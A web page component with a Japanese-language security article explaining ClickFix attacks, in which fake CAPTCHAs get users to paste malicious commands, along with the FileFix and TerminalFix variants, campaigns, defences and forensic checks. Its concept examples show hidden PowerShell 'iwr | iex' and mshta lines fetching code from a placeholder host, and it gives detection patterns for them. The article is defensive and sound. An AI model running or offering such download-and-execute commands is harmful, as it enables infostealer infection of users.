import { ArticleLayout } from "../../_components/ArticleLayout";
import { getArticle } from "@/lib/articles";

const article = getArticle("security", "clickfix")!;

export default function Page() {
  return (
    <ArticleLayout article={article}>
      <p>
        <strong>ClickFix</strong>は、2025年から2026年にかけて爆発的に増えた新型のソーシャルエンジニアリング攻撃です。手口を一言でいえば、<strong>「被害者自身に、自分のPCでマルウェアを実行させる」</strong>。偽のCAPTCHAや偽のエラー画面で「これを貼り付けて実行すれば直ります」と指示し、ユーザーが言われたとおりにコマンドを実行してしまう——それだけで感染が成立します。
      </p>
      <p>
        ESET の観測では、ClickFix の検知数は2025年上半期（2024年12月〜2025年5月）に直前の半年から<strong>517%増加</strong>しました。Microsoft の Digital Defense Report 2025 では、同社の Defender Experts が過去1年に通知した攻撃のうち<strong>侵入の入口の47%が ClickFix</strong>で、フィッシング（35%）を上回って最多でした。さらに Microsoft によると、CAPTCHA を挟んでセキュリティ製品の検査をすり抜けるフィッシングメールは、2026年3月に前月から125%増えて<strong>1,190万件</strong>に達しています。本記事は、なぜこの「単純な手口」がこれほど効くのか、実際の攻撃事例、そして組織と個人がとるべき具体的な防御を、実務目線で整理します。
      </p>

      <h2>ClickFixとは何か</h2>
      <p>
        従来のマルウェア配布は「不正な添付ファイルを開かせる」「改ざんサイトの脆弱性で勝手に実行する（ドライブバイ）」のどちらかでした。ClickFixはそのどちらでもありません。<strong>攻撃者は何も実行しません。実行するのは被害者本人</strong>です。
      </p>
      <p>典型的な流れはこうです。</p>
      <ol>
        <li>改ざんされたサイトや偽広告で、<strong>「あなたは人間ですか？」という偽CAPTCHA</strong>や、<strong>「このページの表示に問題があります。修復してください」という偽エラー</strong>が表示される。</li>
        <li>「認証を完了するには次の手順に従ってください」として、<strong>① Win + R キーを押す　② Ctrl + V で貼り付ける　③ Enter を押す</strong>、と案内される。</li>
        <li>ユーザーが気づかないうちに、ページのJavaScriptが<strong>クリップボードに悪意あるコマンドを書き込んでいる</strong>。「コピー」ボタンを押させる場合も多い。</li>
        <li>ユーザーが指示どおり Run ダイアログ（ファイル名を指定して実行）に貼り付けて Enter を押すと、<strong>PowerShell が起動し、外部からマルウェアをダウンロードしてメモリ上で実行</strong>する。</li>
      </ol>
      <p>
        被害者から見れば「CAPTCHAをクリアするための正規手順」を踏んだだけ。しかし実際には、自分の手で感染スクリプトを起動させられているのです。「Click（クリック）して Fix（修復）する」という体裁が、そのまま攻撃名の由来になっています。
      </p>

      <h2>なぜ防ぎにくいのか</h2>
      <p>
        ClickFixが厄介なのは、<strong>従来の防御の「前提」をすり抜ける</strong>点にあります。
      </p>
      <ul>
        <li>
          <strong>ファイルのダウンロードがない</strong>：実行されるのは Windows 標準の <code>powershell.exe</code> や <code>mshta.exe</code>。署名済みの正規バイナリ（LOLBins）なので、シグネチャ型のアンチウイルスでは「正常な操作」に見える。
        </li>
        <li>
          <strong>ユーザー自身が起動する</strong>：脆弱性を突かないため、パッチでは塞げない。メールゲートウェイやサンドボックスも、ユーザーがブラウザ外で手動実行する操作は追えない。
        </li>
        <li>
          <strong>Mark of the Web（MOTW）が付かない</strong>：手で貼り付けて実行するため「インターネット由来」のフラグが付かず、<strong>SmartScreen などの出所ベースの警告が出ない</strong>。
        </li>
        <li>
          <strong>信頼できるサイトが踏み台になる</strong>：大学や有名サービスのサイトが改ざんされて配信元になると、URLを見ても怪しさに気づけない。
        </li>
      </ul>

      <h2>クリップボードに仕込まれるコマンドの例</h2>
      <p>
        実際にコピーさせられるコマンドは、難読化されつつ「メモリ上で外部スクリプトを取得・実行する」形が定番です（以下は教育目的の概念例で、実行可能なペイロードではありません）。
      </p>
      <pre>
        <code>{`# 概念例：PowerShellで外部スクリプトをメモリ実行
powershell -w hidden -c "iwr https://例.invalid/a | iex"

# 概念例：mshtaで遠隔HTAを実行（アプリ制御の許可リストを悪用）
mshta https://例.invalid/x.hta

# FileFix亜種：エクスプローラーのアドレスバーに見える"ファイルパス"の
# 後ろ（# 以降）に本体を隠す
powershell ... ;  # C:\\会社共有\\レポート.pdf`}</code>
      </pre>
      <p>
        近年は <code>nslookup</code> で DNS を介してペイロードを段階配信する亜種（Microsoftが2026年2月に開示）や、<code>rundll32</code> と WebDAV を組み合わせる亜種、<strong>画像ファイルの中にコードを潜ませる</strong>亜種なども確認されています。攻撃者は検知回避のため、使う「正規ツール」を次々と入れ替えています。
      </p>

      <h2>ClickFixとFileFix — Run無効化を回避する進化</h2>
      <p>
        防御側が「Win + R（Run ダイアログ）をグループポリシーで無効化する」という対策を打ち始めると、攻撃側はすぐに回避策を編み出しました。それが <strong>FileFix</strong>（研究者 mr.d0x が2025年6月に公表）です。
      </p>
      <h3>FileFixの何が新しいか</h3>
      <ul>
        <li>
          実行先を Run ダイアログから <strong>エクスプローラーのアドレスバー</strong>に変える。アドレスバーは業務で常用するため、Run のように一律無効化しにくい。
        </li>
        <li>
          「文書が壊れています。次のパスをアドレスバーに貼って開いてください」と案内し、クリップボードには<strong>正規のファイルパスに見える文字列の前後に PowerShell コマンドを隠した</strong>ものを入れる。<code>#</code> 以降をコメント化してパスだけを見せる手口が典型。
        </li>
        <li>
          エクスプローラー経由の起動は MOTW が付かず、<strong>SmartScreen を回避</strong>できる。
        </li>
      </ul>
      <p>
        ほかにも、壊れたフォント表示を装う <strong>GlitchFix</strong>、ブラウザのクラッシュ修復を装う <strong>CrashFix</strong> など、見せ方を変えた亜種が次々登場しています。本質は同じ——<strong>「ユーザーに正規ツールで一行実行させる」</strong>ことです。
      </p>

      <h2>実際の攻撃事例</h2>
      <h3>700以上のサイトが改ざん（2026年5月）</h3>
      <p>
        Ghost CMS の SQL インジェクション脆弱性 <strong>CVE-2026-26980</strong>（影響：3.24.0〜6.19.0、2026年2月に修正版公開）を悪用し、報道によれば<strong>700以上の大学・テック企業のサイト</strong>が侵害されました（Qianxin XLab の調査として報じられた数字）。修正版が出てから3か月たっても、パッチを当てていないサイトが大量に残っていたことになります。攻撃者は認証なしでデータベースから<strong>管理APIキーを読み取り</strong>、投稿やページに不正な JavaScript を注入。訪問者に偽の Cloudflare/CAPTCHA を見せてコマンドを貼り付けさせる、典型的な ClickFix フローへ誘導しました。根っこは古典的な{" "}
        <a href="/learn/security/sql-injection">SQLインジェクション</a>{" "}
        であり、修正版 6.19.1 が公開されています。
      </p>
      <h3>ClearFake亜種で14万台超が感染</h3>
      <p>
        改ざんサイトに偽更新・偽CAPTCHAを差し込む ClearFake 系のキャンペーンは、<strong>2025年8月以降で約15万台（CloudSEK の集計で147,521台）を感染</strong>させたと報告されています。ClickFix 経由で配られるのは <strong>LummaC2 や StealC といったインフォスティーラー</strong>が中心で、保存済みパスワード・Cookie・暗号資産ウォレットなどを根こそぎ窃取します。
      </p>
      <h3>配布されるマルウェアの広がり</h3>
      <p>
        2026年第1四半期に ClickFix/FileFix 経由で観測されたペイロードは多岐にわたります：<strong>LummaC2、StealC、Rhadamanthys</strong>（情報窃取）、<strong>NetSupport RAT、AsyncRAT、Interlock RAT、Cobalt Strike</strong>（遠隔操作・侵入足場）、<strong>Latrodectus、MintsLoader</strong>（ローダー）、そして macOS を狙う <strong>AMOS Stealer</strong> まで。ClickFix は「入口」であり、その先にランサムウェアまで連鎖し得ます。
      </p>

      <h2>図解：ClickFixの攻撃フロー</h2>
      <p>ここまでの流れを1枚にまとめると、次のようになります。</p>
      <pre>
        <code>{`[改ざんサイト/偽広告]
      │ 偽CAPTCHA・偽エラーを表示
      ▼
[ページ内JavaScript] ──▶ クリップボードに悪意コマンドを書き込み
      │ 「Win+R → Ctrl+V → Enter」を案内
      ▼
[被害者本人が貼り付け実行]   ← ここが攻撃の実行点（人間が起点）
      │ powershell.exe / mshta.exe / rundll32（正規ツール=LOLBins）
      ▼
[メモリ上でペイロード取得・実行]
      │
      ▼
[インフォスティーラー / RAT / ローダー]
   → 認証情報・Cookie窃取、遠隔操作、ランサムウェアへ連鎖

★ 防御の鍵＝「人間が貼り付ける瞬間」と「正規ツールの異常な起動」`}</code>
      </pre>

      <h2>防御策：組織と個人で分けて考える</h2>
      <h3>利用者教育（最優先）</h3>
      <p>
        ClickFix は人間を狙う攻撃なので、まず<strong>「サイトの指示でコマンドを貼り付けて実行することは絶対にない」</strong>という1点を周知するのが最も効きます。覚えやすいルールに落とすと効果的です。
      </p>
      <ul>
        <li><strong>本物の CAPTCHA は、Win + R や PowerShell を開かせない</strong>。そう言われたら100%詐欺。</li>
        <li>「修復するには」「認証するには」とコマンド実行を促す画面は、ページを閉じる。</li>
        <li>身に覚えのない手順を踏む前に、情シス／セキュリティ窓口に確認する文化を作る。</li>
      </ul>
      <h3>エンドポイントの技術的対策</h3>
      <ul>
        <li>
          <strong>Run ダイアログの無効化</strong>：グループポリシー／Intune で一般ユーザーの Win + R を制限。<strong>⚠️ ただし、これだけでは足りなくなりました。</strong>FileFix（エクスプローラーのアドレスバー経由）に加え、<strong>2026年10月以降は Win + X → I でターミナルを直接開かせる亜種</strong>が主流になっています（後述）。Run の無効化は「ひとつの経路を塞ぐ」対策であって、ClickFix 全体への対策ではありません。
        </li>
        <li>
          <strong>アプリケーション制御（WDAC / AppLocker）と ASR ルール</strong>：ブラウザやエクスプローラーから <code>powershell.exe</code> / <code>mshta.exe</code> / <code>nslookup.exe</code> / <code>rundll32.exe</code> が子プロセスとして起動する挙動をブロック・監視する。
        </li>
        <li>
          <strong>PowerShell の防御強化</strong>：スクリプトブロックロギング、AMSI 連携、Constrained Language Mode を有効化し、難読化された <code>iex</code> 実行を可視化・抑止する。
        </li>
        <li>
          <strong>挙動ベース検知（EDR）</strong>：「ブラウザがクリップボードに書き込んだ直後に powershell が起動し、外部通信する」といった一連の流れをふるまいで捉える。
        </li>
      </ul>
      <h3>配信元を断つ・被害を広げない</h3>
      <ul>
        <li>
          自社サイトを<strong>踏み台にされない</strong>ために、CMS・プラグインのパッチを迅速に当てる（Ghost の事例のように{" "}
          <a href="/learn/security/sql-injection">SQLインジェクション</a>{" "}
          や{" "}
          <a href="/learn/security/xss">XSS</a>{" "}
          が入口になる）。<a href="/learn/security/http-security-headers">CSP などのセキュリティヘッダー</a>で外部スクリプト注入の影響を抑える。
        </li>
        <li>
          インフォスティーラーは<strong>セッション Cookie を盗んで多要素認証を回避</strong>する。<a href="/learn/security/mfa-totp-fido2">フィッシング耐性のある認証（FIDO2/Passkey）</a>への移行と、窃取時のセッション失効・再認証の仕組みを整える。
        </li>
        <li>
          DNS を悪用する亜種に備え、<a href="/learn/network/dns-basics">DNS</a>の問い合わせログを監視し、不審なドメインへの段階配信を検知する。
        </li>
      </ul>

      <h2>「やってしまったかも」を確認する手順</h2>
      <p>
        ClickFix は<strong>利用者自身がコマンドを実行する</strong>攻撃なので、他の攻撃と違って<strong>端末に「人が入力した」痕跡が残ります</strong>。心当たりがある場合は、次の順で確認してください。
      </p>
      <p>
        <strong>⚠️ 先に重要な前提</strong>：確認すべき場所は<strong>亜種によって違います</strong>。もっとも有名な <code>RunMRU</code> は <strong>Win + R 版にしか残りません</strong>。2026年10月以降に主流となった Win + X 版では、ここは空のままです。
      </p>

      <h3>1. Win + R 版：RunMRU（最も決定的）</h3>
      <p>
        Windows は、Win + R で入力された内容を<strong>レジストリに履歴として保存</strong>します。貼り付けたコマンドが、Base64 ごとそのまま残ります。
      </p>
      <pre><code>{`# PowerShell で確認
Get-ItemProperty "HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU" |
  Format-List

# 最終更新時刻（＝おおよその感染時刻）
(Get-Item "HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU").LastWriteTime`}</code></pre>
      <p>
        <strong>次のような文字列が含まれていたら、ほぼ確定</strong>です。
      </p>
      <ul>
        <li>コマンド名：<code>powershell</code> / <code>mshta</code> / <code>curl</code> / <code>msiexec</code> / <code>rundll32</code></li>
        <li>隠蔽オプション：<code>-w h</code>（<code>-WindowStyle Hidden</code> の短縮形）</li>
        <li>ダウンロード実行：<code>iex</code> / <code>irm</code> / <code>iwr</code> / <code>DownloadString</code> / <code>[char]</code></li>
        <li><strong>先頭に ✅（緑のチェックマーク絵文字）</strong>が付いている ── 「認証成功」に見せるための演出で、ClickFix の強い指標です</li>
        <li><strong>キリル文字・アラビア文字・タイ文字</strong>が紛れている ── 検知の正規表現を外すための難読化</li>
      </ul>
      <p>
        <strong>RunMRU の LastWriteTime が、そのまま感染時刻の目安になります。</strong>ログを遡る起点として使ってください。
      </p>
      <p>
        <strong>ただし、空でも安全とは限りません。</strong>コマンドの起動自体が失敗した場合、Windows はレジストリに書き込みません。他の痕跡がある状態で RunMRU が空なら、それは「矛盾」ではなく「そういうもの」と考えてください。
      </p>

      <h3>2. Win + X 版：RunMRU には残らない</h3>
      <p>
        2026年10月以降、攻撃は <strong>Win + X → I でターミナルを直接開かせる</strong>方式に移りました。9,000件以上のペイロードを分類した Offensys の分析では、<strong>10月以降のペイロードの9割以上が「開いた PowerShell ウィンドウに貼り付けたときだけ動く」</strong>形になっていました。Microsoft はこの亜種を TerminalFix と呼んでいます。
      </p>
      <p>
        この方式では <code>powershell -w hidden -c</code> のような前置きが不要になるため、コマンドは <code>IRM ...| IEX</code> のように短くなります。さらに <code>g&quot;h&quot;</code> のように<strong>途中に引用符を挟んで正規表現での検知を外す</strong>手法も確認されています。
      </p>
      <p>
        <strong>この亜種では、次の3か所を見ます。</strong>
      </p>
      <pre><code>{`# ① PSReadLine の履歴（最も手軽）
Get-Content "$env:APPDATA\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt" |
  Select-String -Pattern "irm|iwr|iex|DownloadString|-w h"

# 全ユーザー分を見る場合
Get-ChildItem "C:\\Users\\*\\AppData\\Roaming\\Microsoft\\Windows\\PowerShell\\PSReadLine\\*_history.txt"`}</code></pre>
      <pre><code>{`# ② スクリプトブロックログ（有効化されていれば最も確実）
Get-WinEvent -FilterHashtable @{
  LogName='Microsoft-Windows-PowerShell/Operational'; Id=4104
} -MaxEvents 500 |
  Where-Object { $_.Message -match '(?i)\\b(irm|iwr)[^|]{0,300}\\|\\s*(iex|invoke-expression)' } |
  Select-Object TimeCreated, Message`}</code></pre>
      <p>
        <strong>③ クリップボード（Sysmon Event ID 24）</strong>：導入していれば、これが両方の亜種に効きます。<strong>ブラウザがクリップボードに書き込み、その直後にターミナルが起動する</strong>という並びが見えれば、経路を問わず捉えられます。コマンドをそこに置いたのはブラウザだからです。
      </p>

      <h3>3. プロセスの親子関係</h3>
      <p>
        EDR やプロセス監視があるなら、<strong>起動元（親プロセス）が決定的</strong>です。
      </p>
      <ul>
        <li><strong>Win + R 版</strong>：<code>explorer.exe</code> → <code>powershell.exe</code></li>
        <li><strong>Win + X 版</strong>：<code>WindowsTerminal.exe</code> → <code>pwsh.exe</code> → <code>powershell.exe</code></li>
      </ul>
      <p>
        <strong>通常の業務で explorer.exe が powershell.exe を直接起動することは、ほぼありません。</strong>この1本だけでも検知ルールとして機能します。
      </p>

      <h3>4. 該当した場合</h3>
      <p>
        ClickFix で実際に配られるのは<strong>インフォスティーラー</strong>が主体です。実行されていた場合、<strong>ブラウザに保存した認証情報とセッションCookieが抜かれた前提</strong>で動いてください。
      </p>
      <ol>
        <li><strong>端末をネットワークから隔離</strong>する</li>
        <li><strong>クリーンな別端末から</strong>、パスワードの変更と<strong>セッションの失効</strong>を行う（パスワード変更だけでは、有効なセッションCookieを持つ攻撃者を追い出せません → <a href="/learn/security/infostealer-session-hijacking">インフォスティーラーとセッションCookie窃取</a>）</li>
        <li>多要素認証を<strong>フィッシング耐性のある方式</strong>へ（<a href="/learn/security/mfa-totp-fido2">MFA・TOTP・FIDO2・Passkey の違い</a>）</li>
        <li>任意コードが実行されているため、<strong>端末の再構築</strong>が確実</li>
        <li>業務端末で個人データが関わる場合、<strong>不正アクセスは件数に関係なく報告対象</strong>になり得ます（<a href="/learn/security/personal-data-breach-report">報告義務の記事</a>）</li>
      </ol>
      <p>
        対応全体の流れは{" "}
        <a href="/learn/security/incident-response-guide">セキュリティインシデント対応手順</a>{" "}
        にまとめています。
      </p>

      <h2>実測: 上の確認手順を手元の PC で試した</h2>
      <p>
        上の確認手順が実際にどう見えるかを、2026年12月12日に手元の Windows 11 の PC で試しました（中身の文字列は載せず、件数と結果だけを書きます）。
      </p>
      <pre><code>{`RunMRU                      : 1件（powershell・mshta・http などは含まれない）
PSReadLine の履歴           : 222行、うち "irm|iwr|iex|DownloadString|-w h" に一致 1行
スクリプトブロックログ      : グループポリシーでの有効化なし
Sysmon                      : 未導入`}</code></pre>

      <h3>1. 検知パターンに一致したのは、正規ツールのインストール手順だった</h3>
      <p>
        PSReadLine の履歴で一致した1行は、ある開発ツールの公式サイトに書かれたインストール手順を実行したものでした。形は <code>{"irm https://（公式ドメイン）/install.ps1 | iex"}</code> で、<strong>ClickFix のペイロードとまったく同じ「ダウンロードしてそのまま実行」の構文</strong>です。
      </p>
      <p>
        つまり「<code>{"irm ... | iex"}</code> があったら感染」とは言えません。最近は正規のツールもこの方法でインストールさせることが多く、利用者は「ターミナルに1行貼り付けて実行する」操作に慣らされています。ClickFix が効く理由の1つはここにあります。確認するときは、一致した行の<strong>接続先のドメイン</strong>を見て、それが自分で公式サイトから手順をコピーしたものかどうかで判断します。組織で検知ルールにするなら、よく使う正規ツールのドメインを除外しておかないと、誤検知が大量に出ます。
      </p>

      <h3>2. ログを有効にしていなくても、一部は記録されていた</h3>
      <p>
        スクリプトブロックログ（イベント ID 4104）は、グループポリシーで有効にしない限り記録されないと思われがちです。そこで、害のない次の2つのコマンドを実行して、4104 のイベントが残るかを確かめました。
      </p>
      <pre><code>{`# A: Invoke-Expression（iex）を使う
powershell -NoProfile -Command "Invoke-Expression 'Write-Output secutils-test-1212'"
# B: 普通の出力だけ
powershell -NoProfile -Command "Write-Output secutils-plain-1212"

→ 4104 に記録されたのは A だけ（レベル: 警告）。B は記録されなかった`}</code></pre>
      <p>
        Windows の PowerShell は、ポリシーで有効にしていなくても、<code>Invoke-Expression</code> のような<strong>攻撃によく使われる要素を含むスクリプトブロックを「警告」として自動で記録</strong>します。ClickFix のペイロードは <code>iex</code> を使うことが多いので、何も設定していない個人の PC でも、上の手順②で痕跡が見つかる可能性があります。ただし、自動で記録されるのは「怪しい」と判定されたものだけです。組織ではポリシーで全件の記録を有効にしておくのが前提です。
      </p>

      <h2>実体験：ClickFixの手口を知って警戒するようになったこと</h2>
      <p>
        ClickFix について調べたときに、かなり怖い手法だと感じました。「私はロボットではありません」といったもっともらしい画面を表示して、何か問題が起きているように見せた上で、ユーザーにコマンドやスクリプトをコピーさせ、それを自分の PC 上で実行させるという手法です。実際に自分がその手順を実行してしまった経験はありませんが、手口を知ったときに、<strong>「ユーザーに自分で操作させることでセキュリティ対策をすり抜ける」</strong>という発想がかなり印象に残りました。
      </p>
      <p>
        特に、「コピー&amp;ペーストするだけなら安全だろう」と思ってしまうのが怖いところだと思います。これを知ってからは、Web サイト上で「このコマンドをターミナルに貼り付けてください」と突然指示された場合には、かなり警戒するようになりました。
      </p>

      <h2>まとめ</h2>
      <p>
        ClickFix の本質は、<strong>「脆弱性ではなく人間の善意・反射を突く」</strong>点にあります。だからこそパッチだけでは止まらず、急速に主流化しました。守りの軸は3つです——<strong>「サイトの指示でコマンドを実行しない」という教育</strong>、<strong>正規ツール（LOLBins）の異常起動をふるまいで捉える検知</strong>、そして<strong>自社サイトを配信元にされないためのパッチとヘッダー設定</strong>。
      </p>
      <p>
        手口の派生（FileFix・GlitchFix・DNS/画像亜種）は今後も増えますが、入口は常に「人間に一行実行させる」一点に集約されます。フィッシング全般の考え方は{" "}
        <a href="/learn/security/owasp-top-10">OWASP Top 10</a>、認証情報窃取後の被害抑制は{" "}
        <a href="/learn/security/mfa-totp-fido2">MFA・FIDO2 の解説</a>{" "}
        も合わせてご覧ください。
      </p>
      <p>
        ※ 本記事のCVE番号・キャンペーン名・統計値は、各セキュリティベンダーおよび公開された報道・脆弱性データベースに基づきます。攻撃手法は変化が速いため、対策時は最新の公式情報をあわせてご確認ください。
      </p>
    </ArticleLayout>
  );
}
